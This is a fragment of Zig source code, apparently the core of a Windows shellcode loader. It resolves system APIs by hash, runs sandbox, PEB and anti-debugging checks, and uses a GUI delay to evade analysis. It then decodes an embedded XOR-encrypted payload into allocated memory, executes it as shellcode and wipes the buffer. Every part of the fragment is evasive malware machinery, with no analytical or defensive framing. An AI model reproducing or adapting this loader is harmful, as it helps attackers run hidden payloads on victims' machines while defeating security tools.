    const pLL: *const fn ([*:0]const u16) callconv(WINAPI) ?windows.HANDLE = @ptrCast(resolveAPI(H_KERNEL32, additiveHash("LoadLibraryW")) orelse return);
    _ = pLL(std.unicode.utf8ToUtf16LeStringLiteral("shell32.dll"));
    _ = pLL(std.unicode.utf8ToUtf16LeStringLiteral("user32.dll"));

    init_app_config();
    if (!verify_env()) {
        dbg("Environment verification failed", .{});
        return;
    }
    if (!preflight()) {
        dbg("Preflight check failed", .{});
        return;
    }
    if (!checkPebQuick()) {
        dbg("PEB check failed", .{});
        return;
    }
    if (!sandbox_check()) {
        dbg("Sandbox check failed", .{});
        return;
    }
    dbg("Running GUI lifecycle delay...", .{});
    run_gui_lifecycle();
    if (is_debugged()) {
        dbg("Anti-debug triggered", .{});
        return;
    }

    dbg("Embedding payload...", .{});
    const RAW_XOR_PAYLOAD = @embedFile("loader_xor.enc");
    const shellcode_len = RAW_XOR_PAYLOAD.len / 9;

    const addr = allocateMemoryIndirect(shellcode_len) orelse return;
    const dest = @as([*]u8, @ptrCast(addr))[0..shellcode_len];
    processPayload(arena, RAW_XOR_PAYLOAD, dest) catch {
        dbg("Payload processing failed", .{});
        return;
    };

    launchShellcode(addr, shellcode_len);
    @memset(dest, 0);
    dbg("Loader finished cleanup", .{});
}
